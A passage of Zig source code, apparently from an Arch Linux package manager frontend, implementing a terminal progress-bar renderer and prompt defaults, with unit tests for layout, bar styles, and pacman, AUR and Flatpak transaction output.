        .sync => "Sync",
        .search => "Search",
        .download => "Download",
        .build => "Build",
        .cleanup => "Cleanup",
        .inspect => "Inspect",
        .configure => "Configure",
        .launch => "Launch",
    };
}

fn startsWithIgnoreCase(value: []const u8, prefix: []const u8) bool {
    return value.len >= prefix.len and std.ascii.eqlIgnoreCase(value[0..prefix.len], prefix);
}

test "Flatpak progress references retain application identity and context" {
    var arena = std.heap.ArenaAllocator.init(std.testing.allocator);
    defer arena.deinit();

    try std.testing.expectEqualStrings(
        "org.freedesktop.Platform (25.08, x86_64, runtime)",
        try formatFlatpakRef(
            arena.allocator(),
            "runtime/org.freedesktop.Platform/x86_64/25.08",
        ),
    );
    try std.testing.expectEqualStrings(
        "org.example.App",
        try formatFlatpakRef(arena.allocator(), "org.example.App"),
    );
}

fn terminalWidth(context: *const runtime.RuntimeContext) usize {
    return terminal.usableWidth(context, baseline_terminal_width, percentage_width);
}

fn progressLayout(terminal_width: usize, configured_bar_width: usize) ProgressLayout {
    const content_width = terminal_width -| percentage_width;
    if (content_width == 0) return .{ .label_width = 0, .gap_width = 0, .bar_width = 0 };
    if (content_width == 1) return .{ .label_width = 0, .gap_width = 0, .bar_width = 1 };

    const gap_width: usize = 1;
    const available = content_width - gap_width;
    // Terminal columns already reflect window resizing and font/DPI scaling.
    // Treat the configured width as its preference at 80 columns, then scale
    // it with the live cell count while preserving useful room for the label.
    const preferred = @max(
        @as(usize, 1),
        ((configured_bar_width *| terminal_width) +| baseline_terminal_width / 2) / baseline_terminal_width,
    );
    const maximum = if (available > minimum_label_width)
        available - minimum_label_width
    else
        @max(@as(usize, 1), available / 3);
    const bar_width = @min(preferred, maximum);
    return .{
        .label_width = available - bar_width,
        .gap_width = gap_width,
        .bar_width = bar_width,
    };
}

const TerminalPrefix = struct {
    bytes: []const u8,
    columns: usize,
};

fn terminalPrefix(value: []const u8, maximum_columns: usize) TerminalPrefix {
    var byte_index: usize = 0;
    var columns: usize = 0;
    while (byte_index < value.len and columns < maximum_columns) : (columns += 1) {
        const sequence_length = std.unicode.utf8ByteSequenceLength(value[byte_index]) catch 1;
        const length: usize = @intCast(sequence_length);
        if (byte_index + length > value.len) {
            byte_index += 1;
            continue;
        }
        _ = std.unicode.utf8Decode(value[byte_index..][0..length]) catch {
            byte_index += 1;
            continue;
        };
        byte_index += length;
    }
    return .{ .bytes = value[0..byte_index], .columns = columns };
}

test "single-pane progress layout scales with terminal width" {
    const narrow = progressLayout(39, 24);
    const baseline = progressLayout(79, 24);
    const wide = progressLayout(159, 24);

    try std.testing.expectEqual(@as(usize, 12), narrow.bar_width);
    try std.testing.expectEqual(@as(usize, 24), baseline.bar_width);
    try std.testing.expectEqual(@as(usize, 48), wide.bar_width);
    try std.testing.expectEqual(@as(usize, 39), narrow.label_width + narrow.gap_width + narrow.bar_width + percentage_width);
    try std.testing.expectEqual(@as(usize, 79), baseline.label_width + baseline.gap_width + baseline.bar_width + percentage_width);
    try std.testing.expectEqual(@as(usize, 159), wide.label_width + wide.gap_width + wide.bar_width + percentage_width);

    const configured = progressLayout(79, 32);
    try std.testing.expectEqual(@as(usize, 32), configured.bar_width);

    const tiny = progressLayout(6, 24);
    try std.testing.expectEqual(@as(usize, 6), tiny.label_width + tiny.gap_width + tiny.bar_width + percentage_width);
}

test "single-pane label truncation preserves UTF-8 boundaries" {
    const prefix = terminalPrefix("pkg-éclair", 6);
    try std.testing.expectEqualStrings("pkg-éc", prefix.bytes);
    try std.testing.expectEqual(@as(usize, 6), prefix.columns);
    try std.testing.expect(std.unicode.utf8ValidateSlice(prefix.bytes));
}

test "single-pane rendered progress line fits detected width" {
    var arena = std.heap.ArenaAllocator.init(std.testing.allocator);
    defer arena.deinit();
    var stdout = std.Io.Writer.Allocating.init(std.testing.allocator);
    defer stdout.deinit();
    var stderr = std.Io.Writer.Allocating.init(std.testing.allocator);
    defer stderr.deinit();
    var environment = std.process.Environ.Map.init(arena.allocator());
    try environment.put("COLUMNS", "40");
    var context: runtime.RuntimeContext = .{
        .allocator = arena.allocator(),
        .io = std.testing.io,
        .stdout = &stdout.writer,
        .stderr = &stderr.writer,
        .environment = &environment,
    };
    var renderer: Renderer = .{
        .context = &context,
        .settings = .{ .bar_width = 24 },
        .no_confirm = true,
        .animate = false,
        .owned_data = std.heap.ArenaAllocator.init(arena.allocator()),
    };
    defer renderer.deinit();

    try renderer.writeBarLine(.{
        .operation_id = 1,
        .name = "a-very-long-package-name.pkg.tar.zst",
        .action = "PackageDownload",
        .current = 50,
        .total = 100,
        .percentage = 50,
    });
    const rendered = stdout.writer.buffered();
    try std.testing.expectEqual(@as(usize, 40), rendered.len);
    try std.testing.expectEqual(@as(u8, '\n'), rendered[rendered.len - 1]);
    try std.testing.expect(std.mem.endsWith(u8, rendered, "  50%\n"));
}

test "single-pane download speed only uses spare label columns" {
    var buffer: [64]u8 = undefined;
    try std.testing.expectEqualStrings("512 B/s", try formatSpeedInto(&buffer, 512));
    try std.testing.expectEqualStrings("1.50 MiB/s", try formatSpeedInto(&buffer, 1572864));
    try std.testing.expectEqualStrings("1023.99 KiB/s", try formatSpeedInto(&buffer, 1048565));

    const Case = struct { columns: []const u8, name: []const u8, shows_speed: bool };
    const cases = [_]Case{
        .{ .columns = "80", .name = "demo.pkg.tar.zst", .shows_speed = true },
        .{ .columns = "80", .name = "a-very-long-package-name-1.0-1-x86_64.pkg.tar.zst", .shows_speed = false },
        .{ .columns = "40", .name = "demo.pkg.tar.zst", .shows_speed = false },
    };
    for (cases) |case| {
        var arena = std.heap.ArenaAllocator.init(std.testing.allocator);
        defer arena.deinit();
        var stdout = std.Io.Writer.Allocating.init(std.testing.allocator);
        defer stdout.deinit();
        var stderr = std.Io.Writer.Allocating.init(std.testing.allocator);
        defer stderr.deinit();
        var environment = std.process.Environ.Map.init(arena.allocator());
        try environment.put("COLUMNS", case.columns);
        var context: runtime.RuntimeContext = .{
            .allocator = arena.allocator(),
            .io = std.testing.io,
            .stdout = &stdout.writer,
            .stderr = &stderr.writer,
            .environment = &environment,
        };
        var renderer: Renderer = .{
            .context = &context,
            .settings = .{ .bar_width = 20 },
            .no_confirm = true,
            .animate = false,
            .owned_data = std.heap.ArenaAllocator.init(arena.allocator()),
        };
        defer renderer.deinit();

        try renderer.writeBarLine(.{
            .operation_id = 1,
            .name = case.name,
            .action = "PackageDownload",
            .current = 50,
            .total = 100,
            .bytes_per_second = 1572864,
            .percentage = 50,
        });
        const rendered = stdout.writer.buffered();
        try std.testing.expectEqual(try std.fmt.parseInt(usize, case.columns, 10), rendered.len);
        try std.testing.expect(std.mem.endsWith(u8, rendered, "  50%\n"));
        try std.testing.expectEqual(case.shows_speed, std.mem.indexOf(u8, rendered, " 1.50 MiB/s ") != null);
        if (case.shows_speed) try std.testing.expect(std.mem.indexOf(u8, rendered, case.name) != null);
    }
}

test "pacman progress bar keeps pellets in place while the mouth advances" {
    const cases = [_]struct { percentage: u8, expected: []const u8 }{
        .{ .percentage = 0, .expected = "co  o  o  " },
        .{ .percentage = 30, .expected = "---Co  o  " },
        .{ .percentage = 40, .expected = "----c  o  " },
        .{ .percentage = 100, .expected = "----------" },
    };
    for (cases) |case| {
        // The mouth follows each bar's own fill, not the shared frame counter.
        for ([_]usize{ 0, 1 }) |frame| {
            var bar = std.Io.Writer.Allocating.init(std.testing.allocator);
            defer bar.deinit();
            try renderBar(&bar.writer, case.percentage, frame, .pacman, 10, true);
            try std.testing.expectEqualStrings(case.expected, bar.written());
        }
    }
    var empty = std.Io.Writer.Allocating.init(std.testing.allocator);
    defer empty.deinit();
    try renderBar(&empty.writer, 50, 0, .pacman, 0, true);
    try std.testing.expectEqualStrings("", empty.written());
}

fn renderBar(
    writer: *std.Io.Writer,
    percentage: u8,
    frame: usize,
    style: ProgressStyle,
    width: usize,
    ascii_only: bool,
) !void {
    const filled = width * percentage / 100;
    switch (style) {
        .shell => {
            if (width == 0) return;
            if (percentage >= 100) {
                try writer.splatByteAll('=', width);
                return;
            }
            // One cell for the two valves, opening and closing on progress updates.
            // Keep the shell visible even before the first cell is filled.
            const position = @min(filled, width - 1);
            try writer.splatByteAll(' ', position);
            try writer.writeByte(if (frame & 1 == 0) '<' else '=');
            for (position + 1..width) |index| {
                try writer.writeByte(if (index % 2 == 0) '.' else ' ');
            }
        },
        .blocks => {
            if (ascii_only) {
                try writer.splatByteAll('#', filled);
                try writer.splatByteAll('-', width - filled);
            } else {
                for (0..filled) |_| try writer.writeAll("█");
                for (filled..width) |_| try writer.writeAll("░");
            }
        },
        .pacman => {
            // Like pacman: pellets stay on every third column counted from the
            // end, and each bar's mouth toggles as its own fill advances.
            try writer.splatByteAll('-', filled);
            if (filled < width) {
                try writer.writeByte(if (filled % 2 == 1) 'C' else 'c');
                for (filled + 1..width) |index| {
                    try writer.writeByte(if ((width - index) % 3 == 0) 'o' else ' ');
                }
            }
        },
        .nerdfont => {
            if (ascii_only) {
                try writer.splatByteAll('#', filled);
                try writer.splatByteAll('-', width - filled);
            } else {
                for (0..width) |index| {
                    if (index == 0) {
                        try writer.writeAll(if (filled > 0) "" else "");
                    } else if (index == width - 1) {
                        try writer.writeAll(if (percentage < 100) "" else "");
                    } else {
                        try writer.writeAll(if (filled > index) "" else "");
                    }
                }
            }
        },
    }
}

test "single-pane shell style defaults and legacy selections" {
    try std.testing.expectEqual(ProgressStyle.shell, (Settings{}).progress_style);
    try std.testing.expectEqual(ProgressStyle.shell, parseProgressStyle("sHeLl"));
    try std.testing.expectEqual(ProgressStyle.shell, parseProgressStyle("unknown"));
    try std.testing.expectEqual(ProgressStyle.blocks, parseProgressStyle("blocks"));
    try std.testing.expectEqual(ProgressStyle.pacman, parseProgressStyle("pacman"));
    try std.testing.expectEqual(ProgressStyle.nerdfont, parseProgressStyle("nerdfont"));
}

test "single-pane shell opens and closes across progress including narrow bars" {
    const Case = struct { percentage: u8, frame: usize, width: usize, expected: []const u8 };
    const cases = [_]Case{
        .{ .percentage = 0, .frame = 0, .width = 10, .expected = "< . . . . " },
        .{ .percentage = 0, .frame = 1, .width = 10, .expected = "= . . . . " },
        .{ .percentage = 50, .frame = 0, .width = 10, .expected = "     <. . " },
        .{ .percentage = 50, .frame = 1, .width = 10, .expected = "     =. . " },
        .{ .percentage = 99, .frame = 0, .width = 10, .expected = "         <" },
        .{ .percentage = 100, .frame = 0, .width = 10, .expected = "==========" },
        .{ .percentage = 100, .frame = 1, .width = 10, .expected = "==========" },
        .{ .percentage = 0, .frame = 0, .width = 0, .expected = "" },
        .{ .percentage = 100, .frame = 1, .width = 0, .expected = "" },
        .{ .percentage = 0, .frame = 0, .width = 1, .expected = "<" },
        .{ .percentage = 99, .frame = 1, .width = 1, .expected = "=" },
        .{ .percentage = 100, .frame = 0, .width = 1, .expected = "=" },
    };
    // Shell is ASCII in both interactive and plain output modes.
    for ([_]bool{ false, true }) |ascii_only| {
        for (cases) |case| {
            var output_buffer = std.Io.Writer.Allocating.init(std.testing.allocator);
            defer output_buffer.deinit();
            try renderBar(&output_buffer.writer, case.percentage, case.frame, .shell, case.width, ascii_only);
            try std.testing.expectEqualStrings(case.expected, output_buffer.writer.buffered());
        }
    }
}

fn automaticResponse(kind: PackageManager.OperationQuestionKind) PackageManager.OperationQuestionResponse {
    return switch (kind) {
        .confirmation, .confirm_transaction, .review_changes => .accepted,
        .import_pgp_key => .declined,
        .select_one, .select_provider => .{ .choice = 0 },
        .select_many, .select_optional_dependencies => .{ .choices = &.{} },
    };
}

fn safeReviewDefault(question: PackageManager.OperationQuestion) PackageManager.OperationQuestionResponse {
    return switch (question.default_response) {
        .accepted => .accepted,
        else => .declined,
    };
}

fn hasSecurityFindings(question: PackageManager.OperationQuestion) bool {
    const review = question.review orelse return false;
    return review.findings.len != 0;
}

fn allOptionalDependenciesInstalled(question: PackageManager.OperationQuestion) bool {
    for (question.options) |option| {
        if (!option.is_installed) return false;
    }
    return true;
}

fn isRemovalQuestion(question: PackageManager.OperationQuestion) bool {
    return question.kind == .confirm_transaction and
        question.transaction_plan != null and question.transaction_plan.?.action == .remove;
}

fn defaultResponse(question: PackageManager.OperationQuestion) PackageManager.OperationQuestionResponse {
    return switch (question.default_response) {
        .default, .deferred => automaticResponse(question.kind),
        else => question.default_response,
    };
}

test "redirected single-pane output suppresses intermediate progress and finalizes transactions" {
    var temporary = std.testing.tmpDir(.{});
    defer temporary.cleanup();
    var absolute_buffer: [std.Io.Dir.max_path_bytes]u8 = undefined;
    const absolute_length = try temporary.dir.realPath(std.testing.io, &absolute_buffer);

    var arena = std.heap.ArenaAllocator.init(std.testing.allocator);
    defer arena.deinit();
    var stdout = std.Io.Writer.Allocating.init(std.testing.allocator);
    defer stdout.deinit();
    var stderr = std.Io.Writer.Allocating.init(std.testing.allocator);
    defer stderr.deinit();
    var environment = std.process.Environ.Map.init(arena.allocator());
    try environment.put("XDG_CONFIG_HOME", absolute_buffer[0..absolute_length]);
    try environment.put("COLUMNS", "80");
    var context: runtime.RuntimeContext = .{
        .allocator = arena.allocator(),
        .io = std.testing.io,
        .stdout = &stdout.writer,
        .stderr = &stderr.writer,
        .environment = &environment,
    };
    var renderer = try Renderer.init(&context, true);
    var operation_context = PackageManager.OperationContext.init(arena.allocator(), std.testing.io);
    defer {
        renderer.detach();
        operation_context.deinit();
        renderer.deinit();
    }
    try renderer.attach(&operation_context);

    try renderer.begin("Synchronizing package databases...");
    var operation = operation_context.begin(.{ .backend = .download, .kind = .download, .subject = "extra.db" });
    operation.reportError(error.TestRecoverableFailure, "optional cleanup failed", "test", null, true);
    operation.reportError(error.TestFatalFailure, "required transaction failed", "test", null, false);
    operation.status(.information, "Download started", "download.start", null);
    operation.progress(.{ .completed = 50, .total = 100, .percentage = 50, .stage = "download" });
    operation.progress(.{ .completed = 100, .total = 100, .percentage = 100, .stage = "download" });
    operation.status(.success, "Download completed", "download.complete", null);
    var package_download = operation_context.begin(.{ .backend = .download, .kind = .download, .subject = "demo.pkg.tar.zst" });
    package_download.progress(.{
        .stage = "download",
        .completed = 1024,
        .total = 1024,
        .percentage = 100,
        .bytes_completed = 1024,
        .bytes_total = 1024,
        .bytes_per_second = 512,
    });
    package_download.finish(.success);
    operation.status(.information, "post-install output", "alpm.scriptlet", null);
    operation.progress(.{ .stage = "hook", .message = "Refreshing system state" });
    operation.status(.warning, "/etc/demo.conf", "alpm.pacnew", null);
    operation.status(.warning, "/etc/old.conf.pacsave", "alpm.pacsave", null);
    operation.status(.information, "core/new replaces old", "alpm.replaces", null);
    operation.finish(.success);
    var install = operation_context.begin(.{ .backend = .alpm, .kind = .install, .subject = "demo" });
    install.progress(.{ .completed = 1, .total = 1, .percentage = 100, .native_code = 1 });
    const before_completion = stdout.writer.buffered().len;
    install.packageStatus(.information, "Package operation completed.", "alpm.package_upgraded", 12, "demo");
    try std.testing.expectEqual(before_completion, stdout.writer.buffered().len);
    install.finish(.success);
    var flatpak = operation_context.begin(.{ .backend = .flatpak, .kind = .install, .subject = "org.example.App" });
    flatpak.progress(.{ .percentage = 100, .stage = "Downloading", .message = "org.example.App" });
    flatpak.status(.success, "Flatpak installed", "flatpak.success", null);
    flatpak.finish(.success);
    var aur = operation_context.begin(.{ .backend = .aur, .kind = .build, .subject = "aur-demo" });
    aur.progress(.{ .percentage = 100, .message = "aur-demo", .native_code = 200 });
    aur.finish(.success);
    try renderer.finish(true);

    const rendered = stdout.writer.buffered();
    try std.testing.expect(std.mem.indexOf(u8, rendered, ":: Synchronizing package databases...") != null);
    try std.testing.expect(std.mem.indexOf(u8, rendered, ":: Retrieving packages...") != null);
    try std.testing.expectEqual(@as(usize, 1), std.mem.count(u8, rendered, "DatabaseDownload extra.db"));
    try std.testing.expectEqual(@as(usize, 1), std.mem.count(u8, rendered, "PackageDownload demo.pkg.tar.zst"));
    try std.testing.expect(std.mem.indexOf(u8, rendered, "100%") != null);
    try std.testing.expect(std.mem.indexOf(u8, rendered, "Download started") == null);
    try std.testing.expect(std.mem.indexOf(u8, rendered, "Download completed") == null);
    try std.testing.expect(std.mem.indexOf(u8, rendered, "warning: optional cleanup failed") != null);
    try std.testing.expect(std.mem.indexOf(u8, rendered, "error: required transaction failed") != null);
    try std.testing.expect(std.mem.indexOf(u8, rendered, "Scriptlet: post-install output") != null);
    try std.testing.expect(std.mem.indexOf(u8, rendered, "Hook: Refreshing system state") != null);
    try std.testing.expect(std.mem.indexOf(u8, rendered, ":: pacnew stored @ /etc/demo.conf.pacnew") != null);
    try std.testing.expect(std.mem.indexOf(u8, rendered, ":: pacsave stored @ /etc/old.conf.pacsave") != null);
    try std.testing.expect(std.mem.indexOf(u8, rendered, ":: core/new replaces old") != null);
    try std.testing.expect(std.mem.indexOf(u8, rendered, "UpgradeStart demo") != null);
    try std.testing.expect(std.mem.indexOf(u8, rendered, "Downloading org.example.App") != null);
    try std.testing.expect(std.mem.indexOf(u8, rendered, "Flatpak installed") != null);
    try std.testing.expect(std.mem.indexOf(u8, rendered, "MakepkgBuild aur-demo") != null);
    try std.testing.expect(std.mem.indexOf(u8, rendered, ":: Transaction complete.") != null);
    try std.testing.expect(std.mem.indexOf(u8, rendered, " 50%") == null);
}

test "single-pane suppresses optional dependency prompt when every option is already installed" {
    var arena = std.heap.ArenaAllocator.init(std.testing.allocator);
    defer arena.deinit();
    var stdout = std.Io.Writer.Allocating.init(std.testing.allocator);
    defer stdout.deinit();
    var stderr = std.Io.Writer.Allocating.init(std.testing.allocator);
    defer stderr.deinit();
    var stdin = std.Io.Reader.fixed("1\n");
    var context: runtime.RuntimeContext = .{
        .allocator = arena.allocator(),
        .io = std.testing.io,
        .stdin = &stdin,
        .stdout = &stdout.writer,
        .stderr = &stderr.writer,
    };
    var renderer = try Renderer.init(&context, false);
    var operation_context = PackageManager.OperationContext.init(arena.allocator(), std.testing.io);
    defer {
        renderer.detach();
        operation_context.deinit();
        renderer.deinit();
    }
    try renderer.attach(&operation_context);

    const options = [_]PackageManager.OperationQuestionOption{
        .{ .id = "foot-terminfo", .label = "foot-terminfo", .description = "Terminal info", .is_installed = true },
        .{ .id = "libnotify", .label = "libnotify", .description = "Desktop notifications", .is_installed = true },
    };
    var operation = operation_context.begin(.{
        .backend = .aur,
        .kind = .install,
        .subject = "foot-git",
    });
    const stdout_before = stdout.writer.buffered().len;
    const stderr_before = stderr.writer.buffered().len;

    var answer = try operation.ask(.{
        .kind = .select_optional_dependencies,
        .prompt = "Select optional dependencies for foot-git",
        .options = &options,
    });
    defer answer.deinit(arena.allocator());

    try std.testing.expect(answer.response == .choices);
    try std.testing.expectEqual(@as(usize, 0), answer.response.choices.len);
    try std.testing.expectEqual(stdout_before, stdout.writer.buffered().len);
    try std.testing.expectEqual(stderr_before, stderr.writer.buffered().len);

    var empty_answer = try operation.ask(.{
        .kind = .select_optional_dependencies,
        .prompt = "This empty optional dependency question must not be displayed",
        .options = &.{},
    });
    defer empty_answer.deinit(arena.allocator());

    try std.testing.expect(empty_answer.response == .choices);
    try std.testing.expectEqual(@as(usize, 0), empty_answer.response.choices.len);
    try std.testing.expectEqual(stdout_before, stdout.writer.buffered().len);
    try std.testing.expectEqual(stderr_before, stderr.writer.buffered().len);

    const remaining_input = try stdin.takeDelimiter('\n');
    try std.testing.expect(remaining_input != null);
    try std.testing.expectEqualStrings("1", remaining_input.?);

    operation.finish(.success);
}
test "single-pane clears unknown-length bars on completion and suppresses AUR metadata" {
    var temporary = std.testing.tmpDir(.{});
    defer temporary.cleanup();
    var absolute_buffer: [std.Io.Dir.max_path_bytes]u8 = undefined;
    const absolute_length = try temporary.dir.realPath(std.testing.io, &absolute_buffer);

    var arena = std.heap.ArenaAllocator.init(std.testing.allocator);
    defer arena.deinit();
    var stdout = std.Io.Writer.Allocating.init(std.testing.allocator);
    defer stdout.deinit();
    var stderr = std.Io.Writer.Allocating.init(std.testing.allocator);
    defer stderr.deinit();
    var environment = std.process.Environ.Map.init(arena.allocator());
    try environment.put("XDG_CONFIG_HOME", absolute_buffer[0..absolute_length]);
    try environment.put("COLUMNS", "80");
    var context: runtime.RuntimeContext = .{
        .allocator = arena.allocator(),
        .io = std.testing.io,
        .stdout = &stdout.writer,
        .stderr = &stderr.writer,
        .environment = &environment,
        .stdin_is_tty = true,
        .stdout_is_tty = true,
    };
    var renderer = try Renderer.init(&context, true);
    var operation_context = PackageManager.OperationContext.init(arena.allocator(), std.testing.io);
    defer {
        renderer.detach();
        operation_context.deinit();
        renderer.deinit();
    }
    try renderer.attach(&operation_context);

    var first = operation_context.begin(.{
        .backend = .download,
        .kind = .download,
        .subject = "same-name.pkg.tar.zst",
    });
    first.progress(.{
        .stage = "download",
        .bytes_completed = 4096,
    });
    try std.testing.expectEqual(@as(usize, 1), renderer.bars.items.len);
    try std.testing.expectEqual(first.envelope.operation_id, renderer.bars.items[0].operation_id);

    var second = operation_context.begin(.{
        .backend = .download,
        .kind = .download,
        .subject = "same-name.pkg.tar.zst",
    });
    second.progress(.{
        .stage = "download",
        .bytes_completed = 8192,
    });
    try std.testing.expectEqual(@as(usize, 2), renderer.bars.items.len);

    first.finish(.success);
    try std.testing.expectEqual(@as(usize, 1), renderer.bars.items.len);
    try std.testing.expectEqual(second.envelope.operation_id, renderer.bars.items[0].operation_id);

    var rpc = operation_context.begin(.{
        .backend = .download,
        .kind = .download,
        .subject = "https://aur.archlinux.org/rpc/",
    });
    rpc.progress(.{
        .stage = "aur-http",
        .bytes_completed = 512,
    });
    rpc.finish(.success);
    try std.testing.expectEqual(@as(usize, 1), renderer.bars.items.len);
    try std.testing.expect(std.mem.indexOf(u8, stdout.writer.buffered(), "PackageDownload rpc") == null);

    second.finish(.success);
    try std.testing.expectEqual(@as(usize, 0), renderer.bars.items.len);
}

test "single-pane RLPM processing clears before hooks and preserves concurrent transfers" {
    for ([_]bool{ true, false }) |animate| {
        var temporary = std.testing.tmpDir(.{});
        defer temporary.cleanup();
        var absolute_buffer: [std.Io.Dir.max_path_bytes]u8 = undefined;
        const absolute_length = try temporary.dir.realPath(std.testing.io, &absolute_buffer);

        var arena = std.heap.ArenaAllocator.init(std.testing.allocator);
        defer arena.deinit();
        var stdout = std.Io.Writer.Allocating.init(std.testing.allocator);
        defer stdout.deinit();
        var stderr = std.Io.Writer.Allocating.init(std.testing.allocator);
        defer stderr.deinit();
        var environment = std.process.Environ.Map.init(arena.allocator());
        try environment.put("XDG_CONFIG_HOME", absolute_buffer[0..absolute_length]);
        try environment.put("COLUMNS", "80");
        var context: runtime.RuntimeContext = .{
            .allocator = arena.allocator(),
            .io = std.testing.io,
            .stdout = &stdout.writer,
            .stderr = &stderr.writer,
            .environment = &environment,
            .stdin_is_tty = animate,
            .stdout_is_tty = animate,
        };
        var renderer = try Renderer.init(&context, true);
        var operation_context = PackageManager.OperationContext.init(arena.allocator(), std.testing.io);
        defer {
            renderer.detach();
            operation_context.deinit();
            renderer.deinit();
        }
        try renderer.attach(&operation_context);

        var ui_stdout = std.Io.Writer.Allocating.init(std.testing.allocator);
        defer ui_stdout.deinit();
        var ui_context = context;
        ui_context.stdout = &ui_stdout.writer;
        var reporter: @import("ui_operation.zig").Reporter = .{ .context = &ui_context };
        const ui_subscription = try operation_context.subscribe(.{ .function = @import("ui_operation.zig").Reporter.handle, .data = &reporter });
        defer _ = operation_context.unsubscribe(ui_subscription);

        const rlpm = @import("Shelly_Rlpm");
        const path = absolute_buffer[0..absolute_length];
        var owner = try rlpm.Owner.init(std.testing.io, arena.allocator(), .{ .root = path, .database_path = path }, &.{});
        defer owner.deinit() catch unreachable;
        var transaction = operation_context.begin(.{ .backend = .alpm, .kind = .update });
        defer transaction.finish(.success);
        var adapter: PackageManager.RlpmOperationAdapter = undefined;
        try adapter.init(&owner, &transaction);
        defer adapter.deinit() catch unreachable;
        const cb = owner.options().callbacks;

        // Keep another transfer active to detect accidental clearing of all bars.
        cb.download.?(cb.download_context, .{ .progress = .{ .name = "other.pkg.tar", .downloaded = 4, .total = 8 } });
        try std.testing.expectEqual(@as(usize, if (animate) 1 else 0), renderer.bars.items.len);
        const transfer_id = if (animate) renderer.bars.items[0].operation_id else 0;
        for (0..29) |index| {
            var name_buffer: [64]u8 = undefined;
            const name = try std.fmt.bufPrint(&name_buffer, "package-{d}.pkg.tar.zst", .{index + 1});
            inline for (.{ .verification, .publication }) |stage| {
                cb.download.?(cb.download_context, .{ .processing = .{ .name = name, .stage = stage, .boundary = .start, .position = index + 1, .total = 29 } });
                try std.testing.expectEqual(@as(usize, if (animate) 2 else 0), renderer.bars.items.len);
                cb.download.?(cb.download_context, .{ .processing = .{ .name = name, .stage = stage, .boundary = .done, .position = index + 1, .total = 29 } });
                try std.testing.expectEqual(@as(usize, if (animate) 1 else 0), renderer.bars.items.len);
                if (animate) try std.testing.expectEqual(transfer_id, renderer.bars.items[0].operation_id);
            }
        }
        const before_hook = stdout.writer.buffered().len;
        cb.event.?(cb.event_context, .{ .hook_run = .{ .name = "cache.hook", .description = "Updating cache", .position = 1, .total = 1, .boundary = .start } });
        const hook_output = stdout.writer.buffered()[before_hook..];
        try std.testing.expect(std.mem.indexOf(u8, hook_output, "Hook:") != null);
        try std.testing.expect(std.mem.indexOf(u8, hook_output, "Verifying downloads") == null);
        try std.testing.expect(std.mem.indexOf(u8, hook_output, "Publishing downloads") == null);
        if (animate) try std.testing.expect(std.mem.indexOf(u8, hook_output, "other.pkg.tar") != null);
        try std.testing.expect(!transaction.completed);
        cb.download.?(cb.download_context, .{ .transferred = .{ .name = "other.pkg.tar", .attempt = 1, .downloaded = 8, .result = .updated } });
        try std.testing.expectEqual(@as(usize, 0), renderer.bars.items.len);
        if (!animate) try std.testing.expect(std.mem.indexOf(u8, stdout.writer.buffered(), "\x1b") == null);
        var decoded_frames = std.Io.Writer.Allocating.init(std.testing.allocator);
        defer decoded_frames.deinit();
        var frame_iterator = std.mem.splitSequence(u8, ui_stdout.writer.buffered(), "[/JSON]\n");
        while (frame_iterator.next()) |frame| {
            if (frame.len == 0) continue;
            try std.testing.expect(std.mem.startsWith(u8, frame, "[JSON]"));
            const encoded = frame["[JSON]".len..];
            const length = try std.base64.standard.Decoder.calcSizeForSlice(encoded);
            const decoded = try arena.allocator().alloc(u8, length);
            try std.base64.standard.Decoder.decode(decoded, encoded);
            try decoded_frames.writer.writeAll(decoded);
        }
        const frames = decoded_frames.writer.buffered();
        try std.testing.expectEqual(@as(usize, 58), std.mem.count(u8, frames, "\"ProgressType\":\"IntegrityStart\""));
        try std.testing.expectEqual(@as(usize, 58), std.mem.count(u8, frames, "\"ProgressType\":\"LoadStart\""));
        try std.testing.expect(std.mem.indexOf(u8, frames, "\"PackageName\":\"package-1.pkg.tar.zst\"") != null);
        try std.testing.expect(std.mem.indexOf(u8, frames, "\"Percent\":3,") != null);
        try std.testing.expect(std.mem.indexOf(u8, frames, "\"Percent\":96,") != null);
        try std.testing.expect(!reporter.failed());
    }
}

test "single-pane no-confirm uses the shared automatic question policy" {
    try std.testing.expect(automaticResponse(.confirmation) == .accepted);
    try std.testing.expect(automaticResponse(.import_pgp_key) == .declined);
    try std.testing.expectEqual(@as(usize, 0), automaticResponse(.select_provider).choice);
    try std.testing.expectEqual(@as(usize, 0), automaticResponse(.select_optional_dependencies).choices.len);
}

test "Auto transaction size display scales known sizes and preserves unknowns" {
    var buffer: [64]u8 = undefined;
    const display = fmt.parseSizeDisplay("Auto");
    try std.testing.expectEqualStrings("183.34 MiB", transactionSizeText(&buffer, display, 192243668, .repository));
    try std.testing.expectEqualStrings("1.00 GiB", transactionSizeText(&buffer, display, 1073741824, .repository));
    try std.testing.expectEqualStrings("Resolved by standard transaction", transactionSizeText(&buffer, display, null, .repository));
    try std.testing.expectEqualStrings("Determined during build", transactionSizeText(&buffer, display, null, .aur));
}

test "Auto progress displays byte units and retains ordinary item counts" {
    const test_support = @import("../commands/test_support.zig");
    var tc: test_support.TestContext = .{};
    tc.init();
    defer tc.deinit();
    var renderer = try Renderer.init(&tc.context, true);
    renderer.settings.size_display = fmt.parseSizeDisplay("Auto");
    renderer.animate = true;
    var operation_context = PackageManager.OperationContext.init(tc.arena.allocator(), std.testing.io);
    defer {
        renderer.detach();
        operation_context.deinit();
        renderer.deinit();
    }
    try renderer.attach(&operation_context);
    {
        var operation = operation_context.begin(.{ .backend = .download, .kind = .download, .subject = "demo" });
        defer operation.finish(.success);
        operation.progress(.{ .bytes_completed = 1050, .bytes_total = 1073741824, .percentage = 50 });
        try std.testing.expect(std.mem.indexOf(u8, tc.stdout.writer.buffered(), "(1.03 KiB/1.00 GiB)") != null);
        operation.progress(.{ .bytes_completed = 1048576, .bytes_total = 1073741824, .percentage = 75 });
        try std.testing.expect(std.mem.indexOf(u8, tc.stdout.writer.buffered(), "(1.00 MiB/1.00 GiB)") != null);
    }
    {
        var install = operation_context.begin(.{ .backend = .alpm, .kind = .install, .subject = "demo" });
        defer install.finish(.success);
        install.progress(.{ .completed = 1, .total = 2, .percentage = 50 });
        try std.testing.expect(std.mem.indexOf(u8, tc.stdout.writer.buffered(), "(1/2)") != null);
    }
}

test "single-pane renders complete transaction plans and build-time unknowns" {
    var arena = std.heap.ArenaAllocator.init(std.testing.allocator);
    defer arena.deinit();
    var stdout = std.Io.Writer.Allocating.init(std.testing.allocator);
    defer stdout.deinit();
    var stderr = std.Io.Writer.Allocating.init(std.testing.allocator);
    defer stderr.deinit();
    var context: runtime.RuntimeContext = .{
        .allocator = arena.allocator(),
        .io = std.testing.io,
        .stdout = &stdout.writer,
        .stderr = &stderr.writer,
    };
    var renderer = try Renderer.init(&context, true);
    renderer.settings.size_display = .bytes;
    var operation_context = PackageManager.OperationContext.init(arena.allocator(), std.testing.io);
    defer {
        renderer.detach();
        operation_context.deinit();
